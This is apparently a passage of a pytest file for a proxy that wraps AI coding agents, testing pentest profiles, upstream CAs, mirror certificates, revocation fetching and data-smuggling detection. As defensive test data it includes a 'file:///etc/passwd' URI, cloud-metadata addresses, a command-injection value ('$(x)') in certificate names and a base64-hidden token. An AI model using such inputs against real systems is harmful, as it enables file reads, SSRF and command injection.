    a = s.parse_args(["claude", "--pentest-profile", "web-app-standard"])
    a.pentest_profile_doc = s.pentest_profile_given(a)
    a.no_proxy = False
    if scenario == "happy":
        profile, notes = s.pentest_effective(a)
        assert profile["name"] == "Web app standard" and [level for level, _ in notes] == ["note"]
    elif scenario == "sad":  # a policy that approves at most once keeps the loosening out; without the proxy it does nothing
        a.policy_approval_scope = "once"
        profile, notes = s.pentest_effective(a)
        assert profile["decide"] == {"destructive-sql": "block"} and any(level == "warning" for level, _ in notes)
        b = s.parse_args(["claude", "--pentest-profile", "web-app-standard", "--no-proxy"])
        b.pentest_profile_doc = s.pentest_profile_given(b)
        assert s.pentest_effective(b)[0] is None and "does nothing" in s.pentest_effective(b)[1][0][1]
    else:  # no profile: nothing; the answer is kept
        assert s.pentest_effective(s.parse_args(["claude"])) == (None, [])
        assert s.pentest_effective(a) is s.pentest_effective(a)


def test_pentest_config(scenario):
    a = s.parse_args(["claude", "--pentest-profile", "recon-passive"])
    a.no_proxy = False
    if scenario == "happy":
        a.pentest_profile_doc = s.pentest_profile_given(a)
        assert s.pentest_config(a)["name"] == "Recon (passive)"
    elif scenario == "sad":
        assert s.pentest_config(s.parse_args(["claude"])) is None
    else:  # the proxy.json copy is JSON as it is
        a.pentest_profile_doc = s.pentest_profile_given(a)
        assert json.loads(json.dumps(s.pentest_config(a))) == s.pentest_config(a)


def test_pentest_plan(scenario):
    a = s.parse_args(["claude", "--pentest-profile", "web-app-aggressive"])
    a.no_proxy = False
    if scenario == "happy":
        a.pentest_profile_doc = s.pentest_profile_given(a)
        plan = s.pentest_plan(a)
        assert plan["profile"]["name"] == "Web app aggressive" and plan["warnings"] == [] and len(plan["notes"]) == 1
    elif scenario == "sad":
        assert s.pentest_plan(s.parse_args(["claude"])) is None
    else:  # a policy that approves once: the warnings are said
        a.pentest_profile_doc, a.policy_approval_scope = s.pentest_profile_given(a), "once"
        assert s.pentest_plan(a)["warnings"]


def test_answer_settings(scenario):
    """The proxy's keys for the answers the connection log keeps (the Response pane): defaults response_body_limit (KiB),
    response_media, tls_debug; and tcp_capture_limit (KiB of each direction of a connection that is no HTTP)."""
    a = s.parse_args(["claude"])
    default = {"response_limit": 512 << 10, "response_media": False, "tls_debug": False, "capture_limit": 256 << 10}
    if scenario == "happy":
        a.answer_defaults = {"response_body_limit": 128, "response_media": True, "tls_debug": True,
                             "tcp_capture_limit": 1024}
        assert s.answer_settings(a) == {"response_limit": 128 << 10, "response_media": True, "tls_debug": True,
                                        "capture_limit": 1024 << 10}
    elif scenario == "sad":  # no default, a limit out of range or no number, values that are not true: the defaults
        assert s.answer_settings(a) == default
        for bad in (0, 70000, True, "512", None, 1.5):
            a.answer_defaults = {"response_body_limit": bad, "response_media": "yes", "tls_debug": 1,
                                 "tcp_capture_limit": bad if bad != 0 else -1}
            assert s.answer_settings(a) == default
    else:  # the ends of the range; something that is no dictionary
        a.answer_defaults = {"response_body_limit": 1, "tcp_capture_limit": 0}
        assert s.answer_settings(a)["response_limit"] == 1024 and s.answer_settings(a)["capture_limit"] == 0
        a.answer_defaults = {"response_body_limit": 65536, "tcp_capture_limit": 65536}
        assert s.answer_settings(a)["response_limit"] == 65536 << 10
        assert s.answer_settings(a)["capture_limit"] == 65536 << 10
        a.answer_defaults = ["x"]
        assert s.answer_settings(a)["response_limit"] == 512 << 10


# --- a server's untrusted certificate: mirrored, lifted (user 2026-12-12) ---

def pem_ca(directory):
    """A CA certificate (PEM) made with the openssl tool, in DIRECTORY."""
    directory.mkdir(parents=True, exist_ok=True)
    subprocess.run(["openssl", "req", "-x509", "-newkey", "ec", "-pkeyopt", "ec_paramgen_curve:P-256", "-nodes",
                    "-keyout", str(directory / "ca.key"), "-out", str(directory / "ca.pem"), "-days", "3", "-subj",
                    "/CN=Contract CA"], check=True, capture_output=True)
    return directory / "ca.pem"


def test_tls_host(scenario):
    """The host of --no-inspect and --upstream-ca: a name or *.DOMAIN, lower case."""
    if scenario == "happy":
        assert rt.tls_host("Lab.Example.test.") == "lab.example.test" and rt.tls_host("*.Corp.Example") == "*.corp.example"
    elif scenario == "sad":
        for bad in ("", "a b", "https://x.example", "x.example/path", "-x.example", "x" * 300, None):
            with pytest.raises(ValueError, match="expects a host name"):
                rt.tls_host(bad)
    else:
        assert rt.tls_host("127.0.0.1") == "127.0.0.1" and rt.tls_host("db_1") == "db_1"
        with pytest.raises(ValueError, match="--upstream-ca expects"):
            rt.tls_host("bad host", "--upstream-ca")


def test_upstream_ca_item(scenario):
    if scenario == "happy":
        assert rt.upstream_ca_item("Grid.Example=/etc/ca.pem") == ("grid.example", "/etc/ca.pem")
    elif scenario == "sad":
        for bad in ("grid.example", "grid.example=", "=/x", "bad host=/x", None):
            with pytest.raises(ValueError):
                rt.upstream_ca_item(bad)
    else:
        assert rt.upstream_ca_item("*.corp.example= /a=b.pem ") == ("*.corp.example", "/a=b.pem")


@needs_openssl
def test_read_upstream_ca(scenario, tmp_path):
    """The certificates of a CA file, nothing else of it."""
    ca = pem_ca(tmp_path / "pki")
    if scenario == "happy":
        pem = rt.read_upstream_ca(ca)
        assert pem.count("BEGIN CERTIFICATE") == 1 and pem.endswith("-----\n")
    elif scenario == "sad":
        for path, why in ((tmp_path / "missing.pem", "is not a file"), (tmp_path, "is not a file")):
            with pytest.raises(ValueError, match=why):
                rt.read_upstream_ca(path)
        (tmp_path / "text.pem").write_text("no certificate here\n")
        with pytest.raises(ValueError, match="holds no CA certificate"):
            rt.read_upstream_ca(tmp_path / "text.pem")
        (tmp_path / "broken.pem").write_text("-----BEGIN CERTIFICATE-----\nAAAA\n-----END CERTIFICATE-----\n")
        with pytest.raises(ValueError, match="no certificate OpenSSL reads"):
            rt.read_upstream_ca(tmp_path / "broken.pem")
    else:
        two = tmp_path / "two.pem"
        two.write_text("# a comment\n" + ca.read_text() + "\n" + pem_ca(tmp_path / "pki2").read_text())
        assert rt.read_upstream_ca(two).count("BEGIN CERTIFICATE") == 2
        (tmp_path / "huge.pem").write_text("x" * (rt.UPSTREAM_CA_LIMIT + 1))
        with pytest.raises(ValueError, match="larger than"):
            rt.read_upstream_ca(tmp_path / "huge.pem")


def test_upstream_ca_paths(scenario, tmp_path):
    if scenario == "happy":  # the option's files and the defaults', absolute
        a = argparse.Namespace(upstream_ca=["lab.example=/etc/ca/lab.pem"])
        found = s.upstream_ca_paths(a, {"upstream_ca": {"nas.example": "/etc/ca/nas.pem"}})
        assert found == [Path("/etc/ca/nas.pem"), Path("/etc/ca/lab.pem")]
    elif scenario == "sad":  # nothing given, a damaged value or defaults of another shape: none
        assert s.upstream_ca_paths(argparse.Namespace(upstream_ca=["no-equals-sign"]), {"upstream_ca": ["x"]}) == []
    else:  # a relative path is taken from where the launcher runs (the host source check judges it)
        found = s.upstream_ca_paths(argparse.Namespace(upstream_ca=["lab.example=ca/lab.pem"]), {})
        assert found[0].is_absolute() and found[0].name == "lab.pem"



def test_upstream_ca_paths(scenario, tmp_path):
    """The CA files a start reads (for the project file's host-source check), as absolute normalised paths."""
    a = s.parse_args(["claude", "--no-config"])
    if scenario == "happy":
        a.upstream_ca = [f"grid.example={tmp_path}/ca.pem"]
        assert s.upstream_ca_paths(a, {"upstream_ca": {"b.example": f"{tmp_path}/x/../b.pem"}}) == [
            Path(tmp_path / "b.pem"), Path(tmp_path / "ca.pem")]
    elif scenario == "sad":  # none given, or one that is no HOST=FILE
        assert s.upstream_ca_paths(a, {}) == []
        a.upstream_ca = ["no-equals"]
        assert s.upstream_ca_paths(a, {}) == []
    else:  # a home-relative path is the home's
        a.upstream_ca = ["grid.example=~/ca.pem"]
        assert s.upstream_ca_paths(a, {}) == [Path(os.path.expanduser("~/ca.pem"))]


@needs_openssl
def test_upstream_ca_given(scenario, tmp_path):
    """--upstream-ca and your defaults' upstream_ca: {HOST: the CA's certificates}, the later of a host winning."""
    ca, other = pem_ca(tmp_path / "one"), pem_ca(tmp_path / "two")
    a = s.parse_args(["claude", "--no-config"])
    if scenario == "happy":
        a.upstream_ca = [f"Grid.Example={ca}"]
        found, origins = s.upstream_ca_given(a)
        assert list(found) == ["grid.example"] and found["grid.example"] == rt.read_upstream_ca(ca)
        assert "--upstream-ca" in origins["grid.example"] or "start" in origins["grid.example"]
    elif scenario == "sad":
        assert s.upstream_ca_given(a) == ({}, {})
        a.upstream_ca = [f"grid.example={tmp_path / 'missing.pem'}"]
        with pytest.raises(ValueError, match="is not a file"):
            s.upstream_ca_given(a)
    else:  # your defaults first, a start's option over it for the same host
        a.upstream_ca = [f"b.example={other}", f"a.example={other}"]
        found, origins = s.upstream_ca_given(a, {"upstream_ca": {"a.example": str(ca), "c.example": str(ca)}})
        assert sorted(found) == ["a.example", "b.example", "c.example"] and found["a.example"] == rt.read_upstream_ca(other)
        assert origins["c.example"] == "your defaults (upstream_ca)"


def test_certificate_failure(scenario):
    """Why a server's certificate did not verify, in a word."""
    import ssl as ssl_module

    def failure(code, message="certificate verify failed"):
        exc = ssl_module.SSLCertVerificationError(1, message)
        exc.verify_code, exc.verify_message = code, message
        return rt.certificate_failure(exc)
    if scenario == "happy":
        assert failure(18) == "self-signed" and failure(10) == "expired" and failure(9) == "not yet valid"
        assert failure(62) == "hostname mismatch" and failure(20) == "unknown issuer"
    elif scenario == "sad":  # a code it has no word for: OpenSSL's own message, escaped
        assert failure(7, "certificate signature failure") == "certificate signature failure"
        assert "\x1b" not in failure(None, "weird\x1b[31m")
    else:
        assert rt.certificate_failure(ssl_module.SSLCertVerificationError("certificate verify failed")) == "not trusted"


@needs_openssl
def test_certificate_facts(scenario, tmp_path):
    """What the log and a question say of a certificate."""
    import ssl as ssl_module
    ca = pem_ca(tmp_path / "pki")
    der = ssl_module.PEM_cert_to_DER_cert(ca.read_text())
    if scenario == "happy":
        facts = rt.certificate_facts(der)
        assert facts["common_name"] == "Contract CA" and facts["subject"] == "CN=Contract CA"
        assert len(facts["sha256"]) == 64 and facts["not_after"] > facts["not_before"]
    elif scenario == "sad":  # bytes that are no certificate: the digest alone
        assert list(rt.certificate_facts(b"not a certificate")) == ["sha256"]
    else:  # names: the subject alternative names of a certificate that has them
        directory = tmp_path / "leaf"
        directory.mkdir()
        subprocess.run(["openssl", "req", "-x509", "-newkey", "ec", "-pkeyopt", "ec_paramgen_curve:P-256", "-nodes",
                        "-keyout", str(directory / "k"), "-out", str(directory / "c"), "-days", "3", "-subj", "/CN=a.test",
                        "-addext", "subjectAltName=DNS:a.test,DNS:b.test,IP:192.0.2.7"], check=True, capture_output=True)
        facts = rt.certificate_facts(ssl_module.PEM_cert_to_DER_cert((directory / "c").read_text()))
        assert facts["names"] == ["a.test", "b.test", "192.0.2.7"]


@needs_openssl
def test_certificate_details(scenario, tmp_path):
    """What the revocation check and the record of the interception's hidden properties read of a certificate."""
    import ssl as ssl_module
    if scenario == "happy":  # the URLs of its responder, CA and CRL, must-staple, the signature and the key
        subprocess.run(["openssl", "req", "-x509", "-newkey", "ec", "-pkeyopt", "ec_paramgen_curve:P-256", "-nodes",
                        "-keyout", str(tmp_path / "k"), "-out", str(tmp_path / "c"), "-days", "3", "-subj", "/CN=a.test",
                        "-addext", "authorityInfoAccess=OCSP;URI:http://ocsp.test/o,caIssuers;URI:http://ca.test/i.der",
                        "-addext", "crlDistributionPoints=URI:http://crl.test/c.crl", "-addext", "tlsfeature=status_request"],
                       check=True, capture_output=True)
        details = rt.certificate_details(ssl_module.PEM_cert_to_DER_cert((tmp_path / "c").read_text()))
        assert details["ocsp"] == ["http://ocsp.test/o"] and details["issuers"] == ["http://ca.test/i.der"]
        assert details["crl"] == ["http://crl.test/c.crl"] and details["must_staple"] is True
        assert details["signature"] == "ecdsa-with-SHA256" and details["key"] == "EC 256 bit" and details["weak"] == []
    elif scenario == "sad":  # bytes that are no certificate: nothing is known
        assert rt.certificate_details(b"not a certificate") == {"ocsp": [], "crl": [], "issuers": [], "must_staple": False,
                                                                "weak": []}
    else:  # a URL that is no http(s) one (ldap) is not one to fetch; a short RSA key is weak
        subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:1024", "-nodes", "-keyout", str(tmp_path / "k"), "-out",
                        str(tmp_path / "c"), "-days", "3", "-subj", "/CN=a.test", "-addext",
                        "crlDistributionPoints=URI:ldap://dir.test/c", "-addext", "authorityInfoAccess=OCSP;URI:file:///etc/passwd"],
                       check=True, capture_output=True)
        details = rt.certificate_details(ssl_module.PEM_cert_to_DER_cert((tmp_path / "c").read_text()))
        assert details["crl"] == [] and details["ocsp"] == [] and details["weak"] == ["RSA 1024-bit key"]


def test_revocation_address(scenario):
    """The address a certificate's revocation URL names may be fetched: public always, private only for allow_private,
    link-local (cloud metadata, also v4-mapped) and NAT64 translations never."""
    addr = ipaddress.ip_address
    if scenario == "happy":
        assert rt.revocation_address(addr("8.8.8.8"), False)
        assert rt.revocation_address(addr("10.0.0.5"), True)  # the server itself lives on a private address
        assert not rt.revocation_address(addr("10.0.0.5"), False)
    elif scenario == "sad":
        for text in ("169.254.169.254", "::ffff:169.254.169.254", "fe80::1"):
            assert not rt.revocation_address(addr(text), False)
            assert not rt.revocation_address(addr(text), True)  # never, even for a private server
        assert not rt.revocation_address(addr("127.0.0.1"), False)
    else:
        assert not rt.revocation_address(addr("64:ff9b::a00:1"), True)  # NAT64 of 10.0.0.1
        assert not rt.revocation_address(addr("64:ff9b::808:808"), False)  # of a public one: still a translator
        assert rt.revocation_address(addr("::ffff:8.8.8.8"), False)  # v4-mapped public
        assert rt.revocation_address(addr("::ffff:10.0.0.1"), True)
        assert not rt.revocation_address(addr("::ffff:10.0.0.1"), False)


def test_revocation_fetch(scenario):
    """The bytes a certificate's responder or CRL server answers, bounded; never a private address for a public server."""
    import http.server
    import threading

    class Serve(http.server.BaseHTTPRequestHandler):
        def log_message(self, *args):
            pass

        def do_GET(self):
            body = b"x" * (3000 if self.path == "/big" else 5)
            self.send_response(200)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def do_POST(self):
            body = self.rfile.read(int(self.headers["Content-Length"]))
            self.send_response(200)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
    server = http.server.HTTPServer(("127.0.0.1", 0), Serve)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{server.server_address[1]}"
    try:
        if scenario == "happy":
            assert rt.revocation_fetch(base + "/a", allow_private=True) == b"xxxxx"
            assert rt.revocation_fetch(base + "/a", body=b"request", allow_private=True) == b"request"
        elif scenario == "sad":  # not http(s), or a private address for a public server
            for url in ("file:///etc/passwd", "ftp://x.test/", "http:///nohost", "gopher://127.0.0.1/"):
                with pytest.raises(rt.RevocationUnknown):
                    rt.revocation_fetch(url, allow_private=True)
            with pytest.raises(rt.RevocationUnknown, match="private"):
                rt.revocation_fetch(base + "/a")
        else:  # more than the limit; nobody listening
            with pytest.raises(rt.RevocationUnknown, match="larger"):
                rt.revocation_fetch(base + "/big", limit=100, allow_private=True)
            with pytest.raises(rt.RevocationUnknown):
                rt.revocation_fetch("http://127.0.0.1:9/", allow_private=True)
    finally:
        server.shutdown()
        server.server_close()


@needs_openssl
def test_create_mirror_ca(scenario, tmp_path):
    """The mirror CA of a run: its own key, never the session CA's."""
    run = tmp_path / "run"
    rt.create_ca(run, tmp_path / "ca", bundles=())
    if scenario == "happy":
        mirror = rt.create_mirror_ca(run)
        assert mirror == run / "mirror" and (mirror / "ca.pem").is_file() and (mirror / "ca.key").is_file()
        assert (mirror / "ca.pem").read_bytes() != (run / "ca.pem").read_bytes()
        assert (tmp_path / "ca" / "ca.pem").read_bytes() != (mirror / "ca.pem").read_bytes()  # (not given to the agent)
    elif scenario == "sad":  # without the session's configuration there is no CA to make
        with pytest.raises((RuntimeError, OSError)):
            rt.create_mirror_ca(tmp_path / "no-run")
    else:  # made once: the same files the second time
        first = (rt.create_mirror_ca(run) / "ca.pem").read_bytes()
        assert (rt.create_mirror_ca(run) / "ca.pem").read_bytes() == first


@needs_openssl
def test_mirror_certificate(scenario, tmp_path):
    """A certificate of the mirror CA with a server's own names: a program that trusts the mirror CA sees them."""
    run = tmp_path / "run"
    rt.create_ca(run, tmp_path / "ca", bundles=())
    if scenario == "happy":
        path = rt.mirror_certificate(run, "example.test", ["example.test", "www.example.test", "192.0.2.7"], "example.test")
        text = subprocess.run(["openssl", "x509", "-in", str(path), "-noout", "-ext", "subjectAltName", "-subject"],
                              capture_output=True, text=True).stdout
        assert "DNS:example.test" in text and "DNS:www.example.test" in text and "192.0.2.7" in text
        verify = subprocess.run(["openssl", "verify", "-CAfile", str(run / "mirror" / "ca.pem"), str(path)],
                                capture_output=True, text=True)
        assert verify.returncode == 0
        verify = subprocess.run(["openssl", "verify", "-CAfile", str(tmp_path / "ca" / "ca.pem"), str(path)],
                                capture_output=True, text=True)
        assert verify.returncode != 0  # (the session CA does not vouch for it)
    elif scenario == "sad":  # names that are none are left out: the host stands in
        path = rt.mirror_certificate(run, "example.test", ["bad name;$(x)", "-subj"], "bad;name")
        text = subprocess.run(["openssl", "x509", "-in", str(path), "-noout", "-ext", "subjectAltName"],
                              capture_output=True, text=True).stdout
        assert "DNS:example.test" in text and "bad" not in text
    else:  # made once per set of names
        one = rt.mirror_certificate(run, "example.test", ["a.test"], "a.test")
        assert rt.mirror_certificate(run, "example.test", ["a.test"], "a.test") == one
        assert rt.mirror_certificate(run, "example.test", ["b.test"], "b.test") != one


def test_embed_identifier(scenario):
    url = "https://spdx.org/licenses/MIT.html"
    if scenario == "happy":  # the whole value of a parameter, or a quoted value of a body
        assert rt.embed_identifier(url, url, 0, url, "query", "license", "")
        body = f'{{"license": "{url}"}}'
        assert rt.embed_identifier(url, url, body.index(url), body, "body", None, "")
    elif scenario == "sad":  # a licence SPDX does not list (free characters: review round 2, R2 #6), text beside it
        other = "https://spdx.org/licenses/c2VjcmV0LXRva2Vu.html"
        assert not rt.embed_identifier(other, other, 0, other, "query", "license", "")
        assert not rt.embed_identifier(url, url, 0, url + " more", "query", "license", "")
    else:  # in a path, a header, or base64: judged as before
        assert not rt.embed_identifier(url, url, 0, url, "path", None, "")
        assert not rt.embed_identifier(url, url, 0, url, "query", "license", "base64")


# --- untrusted-certs=allow-logins and the model provider named (user 2026-12-25; tests/test_untrusted_logins.py) ----------

def test_untrusted_named(scenario):
    if scenario == "happy":
        assert rt.untrusted_named("untrusted-certs@api.example.org", "api.example.org")
        assert rt.untrusted_named("untrusted-certs@10.0.0.5", "10.0.0.5")
    elif scenario == "sad":  # the run's value, a domain above it, another kind: not named
        assert not rt.untrusted_named("untrusted-certs", "api.example.org")
        assert not rt.untrusted_named("untrusted-certs@example.org", "api.example.org")
        assert not rt.untrusted_named("relays@api.example.org", "api.example.org")
    else:  # the host as a server name comes (a dot at the end, upper case); nothing for no host
        assert rt.untrusted_named("untrusted-certs@api.example.org", "API.example.org.")
        assert not rt.untrusted_named("untrusted-certs@", "") and not rt.untrusted_named(None, "a.example.org")


def test_untrusted_warning(scenario):
    models = ["api.example.org"]
    if scenario == "happy":
        assert "logins and keys" in rt.untrusted_warning("untrusted-certs", "allow-logins", models)
        assert "model provider api.example.org" in rt.untrusted_warning("untrusted-certs@api.example.org", "allow", models)
    elif scenario == "sad":  # nothing goes to an unverified server that did not before
        assert rt.untrusted_warning("untrusted-certs", "allow", models) is None
        assert rt.untrusted_warning("untrusted-certs@api.example.org", "ask", models) is None
        assert rt.untrusted_warning("relays", "allow", models) is None
    else:  # no decision at all; the provider named with its key: one line
        assert rt.untrusted_warning("bogus@x", "allow-logins", models) is None
        line = rt.untrusted_warning("untrusted-certs@api.example.org", "allow-logins", models)
        assert "its key" in line and "\n" not in line


def test_model_hosts(scenario):
    if scenario == "happy":
        assert s.model_hosts(s.parse_args(["codex"])) == ["api.openai.com", "chatgpt.com", "auth.openai.com"]
    elif scenario == "sad":  # an --llm that cannot be read adds nothing
        a = s.parse_args(["claude"])
        a.llm = "no-such-server-xyz"
        assert s.model_hosts(a) == s.provider_hosts(s.parse_args(["claude"]))
    else:  # an --llm server at an address is a model host too (provider_hosts names only a resolved name)
        a = s.parse_args(["claude"])
        a.llm = "lab"
        a._llm = ("lab", ({"parsed": {"host": "10.0.0.5"}, "name": "lab"}, "m"))
        assert "10.0.0.5" in s.model_hosts(a)
